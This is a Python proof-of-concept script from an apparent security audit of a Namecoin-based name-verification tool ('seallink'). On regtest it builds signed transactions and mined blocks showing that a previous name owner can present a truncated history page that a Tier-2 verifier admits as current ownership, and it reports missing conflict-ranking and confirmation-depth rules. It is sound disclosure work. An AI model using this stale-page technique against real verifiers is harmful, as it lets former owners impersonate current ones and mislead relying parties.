#!/usr/bin/env python3
"""
ARTF-08 PoC - a Tier-2 terminal page proves only a history PREFIX: a previous owner can present "current ownership"
with public headers for up to name_expiry_blocks - 1 blocks after transferring the name; the profile's only mitigation
("MUST cross-check ... k >= 2 providers") has no reconciliation rule, and there is no confirmation-depth parameter.

Claim
-----
  profiles/PROFILE-artifact-v1.md:70   (terminal page: tip < last_update + name_expiry_blocks, current_time -
                                        headers[-1].nTime <= max_tip_age_seconds (5400 s), final_owner_policy ==
                                        expected_owner_policy) - nothing proves the last presented name output is unspent
  profiles/PROFILE-artifact-v1.md:102  ("tail completeness ... MUST rely on cross-querying k >= 2 independent header/RPC
                                        providers or a Tier-1 full node")
  profiles/PROFILE-artifact-v1.md:148  ("Production Tier-2 Gatekeepers MUST cross-check headers and ... pages across
                                        k >= 2 independent header/RPC providers")
  spec/SPEC-02-ledger-and-names.md:29  (Tier 2: "Security rests on at least 1 honest, non-eclipsed source among k")
  tools/seallink_verifier.py:10821-10833 (verify_tier2_name_history_page signature: no min-confirmations / competing-page
                                        inputs); :11159-11163 (only `tip >= last update` and expiry are checked)
No normative text says how two verified-but-different pages are ranked (longest verified update chain on the most-work
header chain wins? majority?), so "1 honest of k" is not achievable from the specification alone.

Scenario (regtest): P1 registers (H) and publishes link.notary (H+1); P1 transfers the name to P2 (H+2); P2 self-updates and
replaces link.notary (H+3); chain continues to H+5.
  * stale page (what P1 can still serve): updates [u0,u1] + the public headers H..H+5, has_more=false -> ADMIT for
    expected_owner_policy=P1 with current_time 60 s after the tip; Tier-1 on the same chain says NAME_OWNER_MISMATCH.
  * honest page: updates [u0..u3] -> ADMIT for P2.  Both pages verify; the verifier API cannot compare them.
  * depth: a terminal page whose last update sits in the tip header itself (1 confirmation) -> ADMIT.
"""
import argparse, copy, json, os, struct, sys

def _find_repo() -> str:
    ap = argparse.ArgumentParser(add_help=False)
    ap.add_argument("--repo")
    a, _ = ap.parse_known_args()
    if a.repo:
        return os.path.abspath(a.repo)
    d = os.path.dirname(os.path.abspath(__file__))
    while True:
        if os.path.exists(os.path.join(d, "tools", "seallink_verifier.py")):
            return d
        nd = os.path.dirname(d)
        if nd == d:
            raise SystemExit("repo root not found (pass --repo)")
        d = nd

REPO = _find_repo()
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(REPO, "tools"))
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def finish(ok: bool, msg: str, why: str = "") -> None:
    if ok:
        print("CONFIRMED: " + msg)
        sys.exit(0)
    print("NOT REPRODUCED: " + (why or msg))
    sys.exit(1)


def load_cases() -> dict:
    with open(os.path.join(REPO, "vectors", "security-conformance.json")) as fh:
        return {c["id"]: c for c in json.load(fh)["cases"]}


def read_lines(rel: str) -> list:
    with open(os.path.join(REPO, rel), encoding="utf-8") as fh:
        return fh.read().split("\n")

# ---------------------------------------------------------------------------------------------------------------------
# Regtest fixture helpers (real raw txs, real BIP-143 ECDSA signatures, real Merkle/witness trees, real regtest PoW).
# ---------------------------------------------------------------------------------------------------------------------

def kp(label):
    sk = sl.deterministic_privkey("audit-d19-artifact:" + label)
    return {"sk": sk, "comp": sl.compressed_pubkey(sk), "xonly": sl.xonly_pubkey(sk)}


def h32(label):
    return sl.sha256(("audit-d19-artifact-hex:" + label).encode()).hex()


def ecdsa_sign(msg32, sk, sighash_byte=0x01):
    d = int.from_bytes(sk, "big")
    z = int.from_bytes(msg32, "big")
    k = int.from_bytes(sl.sha256(b"audit-k:" + sk + msg32), "big") % (sl._N - 1) + 1
    r = sl._point_mul(sl._G, k)[0] % sl._N
    s = (pow(k, sl._N - 2, sl._N) * (z + r * d)) % sl._N
    if s > sl._N // 2:
        s = sl._N - s

    def di(v):
        b = v.to_bytes((v.bit_length() + 7) // 8, "big")
        if b[0] & 0x80:
            b = b"\x00" + b
        return b"\x02" + bytes([len(b)]) + b

    body = di(r) + di(s)
    return b"\x30" + bytes([len(body)]) + body + bytes([sighash_byte])


def enc_tx(version, vins, vouts, witnesses=None, locktime=0):
    out = bytearray(struct.pack("<I", version))
    if witnesses is not None:
        out += b"\x00\x01"
    out += sl._encode_varint(len(vins))
    for v in vins:
        ss = v.get("script_sig", b"")
        out += bytes.fromhex(v["prev_txid"])[::-1] + struct.pack("<I", v["prev_vout"])
        out += sl._encode_varint(len(ss)) + ss + struct.pack("<I", v.get("sequence", 0xFFFFFFFF))
    out += sl._encode_varint(len(vouts))
    for val, spk in vouts:
        out += struct.pack("<Q", val) + sl._encode_varint(len(spk)) + spk
    if witnesses is not None:
        for st in witnesses:
            out += sl._encode_varint(len(st))
            for it in st:
                out += sl._encode_varint(len(it)) + it
    out += struct.pack("<I", locktime)
    return bytes(out)


def merkle(leaves_le):
    n = len(leaves_le)
    branches = [[] for _ in range(n)]
    level = list(leaves_le)
    idxs = list(range(n))
    while len(level) > 1:
        if len(level) & 1:
            level.append(level[-1])
        for i in range(n):
            branches[i].append(level[idxs[i] ^ 1][::-1].hex())
            idxs[i] >>= 1
        level = [sl.dsha256(level[j] + level[j + 1]) for j in range(0, len(level), 2)]
    return level[0], branches


def mine_header(version, prev_le, merkle_le, ntime, nbits=0x207FFFFF):
    tgt = sl.bits_to_target(nbits)
    for nonce in range(1 << 22):
        cand = struct.pack("<I", version) + prev_le + merkle_le + struct.pack("<III", ntime, nbits, nonce)
        if int.from_bytes(sl.dsha256(cand), "little") <= tgt:
            return cand
    raise RuntimeError("no nonce")


def mine_block(height, prev_le, raw_txs, ntime, version=0x00010004, cb_extra_vouts=()):
    """Mine a regtest block [coinbase, *raw_txs(, dummy)] with BIP-141 witness commitment; return header + SPV proof skeletons."""
    raw_txs = list(raw_txs)
    if len(raw_txs) < 2:
        raw_txs.append(enc_tx(2, [{"prev_txid": h32("dummy-%d" % height), "prev_vout": 0, "script_sig": b"\x02\x03\x04"}],
                              [(100_000, b"\x00\x14" + b"\x40" * 20)]))
    txs = [sl.parse_raw_tx(r) for r in raw_txs]
    wroot, wbr = merkle([b"\x00" * 32] + [t["wtxid_le"] for t in txs])
    wres = b"\x00" * 32
    cb_raw = enc_tx(
        2,
        [{"prev_txid": "00" * 32, "prev_vout": 0xFFFFFFFF, "script_sig": b"\x03" + struct.pack("<I", height)[:3] + b"audit"}],
        [(5_000_000_000, b"\x00\x14" + b"\x55" * 20)] + list(cb_extra_vouts) + [(0, b"\x6a\x24\xaa\x21\xa9\xed" + sl.dsha256(wroot + wres))],
        witnesses=[[wres]],
    )
    cb = sl.parse_raw_tx(cb_raw)
    troot, tbr = merkle([cb["txid_le"]] + [t["txid_le"] for t in txs])
    hdr = mine_header(version, prev_le, troot, ntime)
    bh_le = sl.dsha256(hdr)
    proofs = []
    for i, raw in enumerate(raw_txs):
        proofs.append({
            "block_hash": bh_le[::-1].hex(), "block_header_hex": hdr.hex(), "block_height": height,
            "coinbase_merkle_branch": tbr[0], "coinbase_tx_hex": cb_raw.hex(), "tx_hex": raw.hex(), "tx_index": i + 1,
            "txid_branch": tbr[i + 1], "wtxid_branch": wbr[i + 1], "wtxid_coinbase_branch": wbr[0],
        })
    return {"header": hdr, "hash_le": bh_le, "hash": bh_le[::-1].hex(), "height": height, "ntime": ntime, "proofs": proofs}


def spk_of(pol):
    return sl.compile_script_policy(pol)[0]


def name_new_tx(name, rand, trailing_spk, label):
    h20 = sl.hash160(rand + name.encode())
    spk = bytes([sl.OP_NAME_NEW, 20]) + h20 + bytes([sl.OP_2DROP]) + trailing_spk
    return enc_tx(0x7100, [{"prev_txid": h32("fund-" + label), "prev_vout": 0, "script_sig": b"\x01\x01"}],
                  [(1_000_000, spk), (500_000, b"\x00\x14" + b"\x22" * 20)])


def name_op_tx(op, name, value_bytes, prev_raw, prev_vout, signer_pol, signer_sks, out_pol, *, rand=b"", opreturns=(),
               extra_vouts=(), extra_vins=(), extra_wits=None, sighash_byte=0x01, legacy_script_sig=None):
    """Build + sign (BIP-143, P2WPKH or P2WSH multisig) a Namecoin 0x7100 NAME_FIRSTUPDATE / NAME_UPDATE transaction."""
    prev = sl.parse_raw_tx(prev_raw)
    out_spk = spk_of(out_pol)
    if op == "NAME_FIRSTUPDATE":
        nspk = sl.encode_name_output("NAME_FIRSTUPDATE", out_spk, name=name.encode(), rand=rand, value=value_bytes)
    else:
        nspk = sl.encode_name_output("NAME_UPDATE", out_spk, name=name.encode(), value=value_bytes)
    vins = [{"prev_txid": prev["txid"], "prev_vout": prev_vout, "script_sig": legacy_script_sig or b""}] + list(extra_vins)
    vouts = [(1_000_000, nspk), (400_000, b"\x00\x14" + b"\x33" * 20)] + [(0, o) for o in opreturns] + list(extra_vouts)
    unsigned = enc_tx(0x7100, vins, vouts)
    if legacy_script_sig is not None:
        return enc_tx(0x7100, vins, vouts, witnesses=[[]] + list(extra_wits)) if extra_wits else unsigned
    utx = sl.parse_raw_tx(unsigned)
    value = prev["vout"][prev_vout]["value_sat"]
    _, ws = sl.compile_script_policy(signer_pol)
    if signer_pol["kind"] == "key":
        pk = bytes.fromhex(signer_pol["pk"])
        sc = b"\x76\xa9\x14" + sl.hash160(pk) + b"\x88\xac"
        wit = [ecdsa_sign(sl.compute_bip143_sighash(utx, 0, sc, value, sighash_byte), signer_sks[0], sighash_byte), pk]
    else:
        sh = sl.compute_bip143_sighash(utx, 0, ws, value, sighash_byte)
        wit = [b""] + [ecdsa_sign(sh, k, sighash_byte) for k in signer_sks] + [ws]
    return enc_tx(0x7100, vins, vouts, witnesses=[wit] + (list(extra_wits) if extra_wits else [[] for _ in extra_vins]))


def hdr_entry(blk):
    return {"height": blk["height"], "header_hex": blk["header"].hex()}


def upd_proof(blk, idx, prev_raw):
    p = dict(blk["proofs"][idx])
    p["prevout_tx_hex"] = prev_raw.hex()
    return p


def t2_page(name, reg, headers, updates, has_more=False, limit=10, **extra):
    p = {"type": "seallink-tier2-name-history/1", "network": "regtest", "genesis": GENESIS_MAIN, "name": name,
         "registration": reg, "limit": limit, "headers": headers, "updates": updates, "has_more": has_more}
    p.update(extra)
    return p


def new_verifier(**kw):
    return sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=GENESIS_MAIN,
                            enabled_modules=["core", "artifact-notarization"], **kw)

# ---------------------------------------------------------------------------------------------------------------------
# Tier-1 side: drive the REAL tools/nc_rpc_adapter.ColdNamecoinObserver._discover_name_lineages() with a mock
# Namecoin Core RPC serving the very same raw transactions/blocks, then the REAL Tier1Verifier.resolve_name().
# ---------------------------------------------------------------------------------------------------------------------
import nc_rpc_adapter as nca  # noqa: E402


def _verbose_tx(raw, blk, tip_h):
    tx = sl.parse_raw_tx(raw)
    d = {"txid": tx["txid"], "version": tx["version"], "vin": [], "vout": []}
    for v in tx["vin"]:
        e = {"txid": v["prev_txid"], "vout": v["prev_vout"], "scriptSig": {"hex": v["script_sig"].hex()}, "sequence": v["sequence"]}
        if v["witness"]:
            e["txinwitness"] = [w.hex() for w in v["witness"]]
        d["vin"].append(e)
    for o in tx["vout"]:
        d["vout"].append({"n": o["n"], "value": o["value_sat"] / 1e8, "scriptPubKey": {"hex": o["script_pubkey"].hex()}})
    if blk is not None:
        d["blockhash"] = blk["hash"]
        d["confirmations"] = tip_h - blk["height"] + 1
    return d


def tier1_resolve(verifier, name, history, extra_txs, expected_pol, reg, seed_policies=()):
    """history: [(raw_tx, block)] in chain order; extra_txs: [(raw_tx, block)] (e.g. the NAME_NEW tx).
    Returns (lineage_built_by_real_adapter, resolve_name_record, resolve_name_error)."""
    tip = history[-1][1]
    tip_h = tip["height"]
    txs, blocks = {}, {}
    for raw, blk in list(history) + list(extra_txs):
        blocks[blk["hash"]] = blk
        t = _verbose_tx(raw, blk, tip_h)
        txs[t["txid"]] = t
    by_h = {b["height"]: b for b in blocks.values()}

    def rpc(method, *params):
        if method == "name_history":
            out = []
            for raw, blk in history:
                tx = sl.parse_raw_tx(raw)
                # Namecoin Core reports the consensus name output (txid, vout, height) of every confirmed name operation.
                for o in tx["vout"]:
                    spk = o["script_pubkey"]
                    if spk[:1] in (b"\x52", b"\x53") and name.encode() in spk[:3 + len(name)]:
                        out.append({"name": name, "txid": tx["txid"], "vout": o["n"], "height": blk["height"]})
                        break
            return out
        if method == "getrawtransaction":
            if params[0] in txs:
                return txs[params[0]]
            raise RuntimeError("error code: -5 No such mempool or blockchain transaction")
        if method == "getblockheader":
            b = blocks[params[0]]
            return {"hash": b["hash"], "height": b["height"], "confirmations": tip_h - b["height"] + 1, "mediantime": b["ntime"]}
        if method == "getblockhash":
            if params[0] in by_h:
                return by_h[params[0]]["hash"]
            raise RuntimeError("error code: -8 Block height out of range")
        if method == "gettxout":
            return None
        raise RuntimeError("unexpected rpc " + method)

    obs = nca.ColdNamecoinObserver(rpc, [], network="regtest", clock_mode="regtest_deterministic")
    seeds = {sl.compile_script_policy(p)[0].hex(): p for p in seed_policies}   # ScriptPolicy preimages from wire pins
    lins = obs._discover_name_lineages(name, seeds, {}, {})
    assert len(lins) == 1, lins
    lin = lins[0]
    chain = sv.ChainView({
        "network": "regtest", "genesis": GENESIS_MAIN, "tip_height": tip_h, "tip_hash": tip["hash"], "now": tip["ntime"] + 10,
        "names": {name: lin}, "blocks": {b["hash"]: b["height"] for b in blocks.values()},
    })
    rec, err = verifier.resolve_name(name, chain, expected_owner_policy=expected_pol, expected_registration=reg)
    return lin, rec, err


# ---------------------------------------------------------------------------------------------------------------------
# PoC body
# ---------------------------------------------------------------------------------------------------------------------
import inspect  # noqa: E402
import re  # noqa: E402

P1, P2, K1, K2 = kp("p1"), kp("p2"), kp("notary-k1"), kp("notary-k2")
POL1, POL2 = {"kind": "key", "pk": P1["comp"]}, {"kind": "key", "pk": P2["comp"]}
H, T = 750010, 1795220000
name, rand = "id/audit-stale", b"\x07" * 20
val1 = b'{"link":{"notary":"%s"}}' % K1["xonly"].encode()
val2 = b'{"link":{"notary":"%s"}}' % K2["xonly"].encode()
nn = name_new_tx(name, rand, spk_of(POL1), "stale")
u0 = name_op_tx("NAME_FIRSTUPDATE", name, b"{}", nn, 0, POL1, [P1["sk"]], POL1, rand=rand)
b0 = mine_block(H, b"\x00" * 32, [u0], T)
u1 = name_op_tx("NAME_UPDATE", name, val1, u0, 0, POL1, [P1["sk"]], POL1)
b1 = mine_block(H + 1, b0["hash_le"], [u1], T + 600)
u2 = name_op_tx("NAME_UPDATE", name, b"{}", u1, 0, POL1, [P1["sk"]], POL2)            # ownership transfer P1 -> P2
b2 = mine_block(H + 2, b1["hash_le"], [u2], T + 1200)
u3 = name_op_tx("NAME_UPDATE", name, val2, u2, 0, POL2, [P2["sk"]], POL2)            # P2 replaces link.notary
b3 = mine_block(H + 3, b2["hash_le"], [u3], T + 1800)
b4 = mine_block(H + 4, b3["hash_le"], [], T + 2400)
u5 = name_op_tx("NAME_UPDATE", name, val2, u3, 0, POL2, [P2["sk"]], POL2)
b5 = mine_block(H + 5, b4["hash_le"], [u5], T + 3000)
blocks = [b0, b1, b2, b3, b4, b5]
headers = [hdr_entry(b) for b in blocks]
reg = {"txid": sl.parse_raw_tx(u0)["txid"], "vout": 0}
now = b5["ntime"] + 60
v = new_verifier()

stale = t2_page(name, reg, headers, [upd_proof(b0, 0, nn), upd_proof(b1, 0, u0)])
r_stale = v.verify_tier2_name_history_page(stale, POL1, expected_registration=reg, current_time=now)
d = r_stale.details or {}
last_val = d["verified_updates"][-1]["value"] if d.get("verified_updates") else None
print(f"stale prefix page (2 of 5 updates, public headers to tip {H + 5}, tip age 60 s) for expected_owner_policy=P1 -> "
      f"{r_stale.verdict} {r_stale.refusal_code}")
print(f"    final_owner_policy == P1: {d.get('final_owner_policy') == POL1}; verified_tip_height={d.get('verified_tip_height')}; "
      f"last owner-authored value = {last_val}")

honest = t2_page(name, reg, headers, [upd_proof(b0, 0, nn), upd_proof(b1, 0, u0), upd_proof(b2, 0, u1), upd_proof(b3, 0, u2),
                                      upd_proof(b5, 0, u3)])
r_honest = v.verify_tier2_name_history_page(honest, POL2, expected_registration=reg, current_time=now)
print(f"honest full page for expected_owner_policy=P2 -> {r_honest.verdict} {r_honest.refusal_code} "
      f"(last update at tip height {H + 5}: 1 confirmation)")

nn_blk = {"hash": h32("nnblk-stale"), "height": H - 20, "ntime": T - 12000}
hist = [(u0, b0), (u1, b1), (u2, b2), (u3, b3), (u5, b5)]
_, rec1, err1 = tier1_resolve(v, name, hist, [(nn, nn_blk)], POL1, reg)
_, rec2, err2 = tier1_resolve(v, name, hist, [(nn, nn_blk)], POL2, reg)
print(f"Tier-1 resolve_name on the same chain: expected P1 -> {'ADMIT' if err1 is None else 'REFUSE ' + err1}; "
      f"expected P2 -> {'ADMIT' if err2 is None else 'REFUSE ' + err2}")

params = list(inspect.signature(sv.Tier1Verifier.verify_tier2_name_history_page).parameters)
print(f"verify_tier2_name_history_page parameters: {params[1:]}")
has_depth = any(re.search(r"depth|confirm", p) for p in params)
profile = "\n".join(read_lines("profiles/PROFILE-artifact-v1.md"))
rule = re.search(r"most[- ]work|longest|highest[- ]height|majority|conflict", profile, re.I)
sec3 = re.search(r"\n## 3\. .*?\n## 4\. ", profile, re.S).group(0)
depth_rule = re.search(r"min(imum)?[_ ]confirm|confirmation depth|required_depth|operator_min_depth", sec3, re.I)
print(f"profile states a rule for ranking conflicting verified pages / header chains: {bool(rule)}")
print(f"profile §3 states a confirmation-depth rule for SPV updates: {bool(depth_rule)}; verifier has a depth parameter: {has_depth}")
print(f"staleness window on mainnet = name_expiry_blocks - 1 = {sv.DEFAULT_BINDING_PROFILES['main'].name_expiry_blocks - 1} blocks (~250 days)")

ok = (
    (r_stale.verdict, r_stale.refusal_code) == ("ADMIT", None) and d.get("final_owner_policy") == POL1
    and (r_honest.verdict, r_honest.refusal_code) == ("ADMIT", None)
    and err1 == "NAME_OWNER_MISMATCH" and err2 is None and not has_depth and rule is None and depth_rule is None
)
finish(ok, "a previous owner's stale prefix page verifies as current (ADMIT, final_owner_policy == old owner, old link.notary "
           "key) next to the honest page; Tier-1 says NAME_OWNER_MISMATCH; the mandatory k>=2 cross-check has no ranking "
           "rule and Tier-2 has no confirmation-depth rule/parameter")
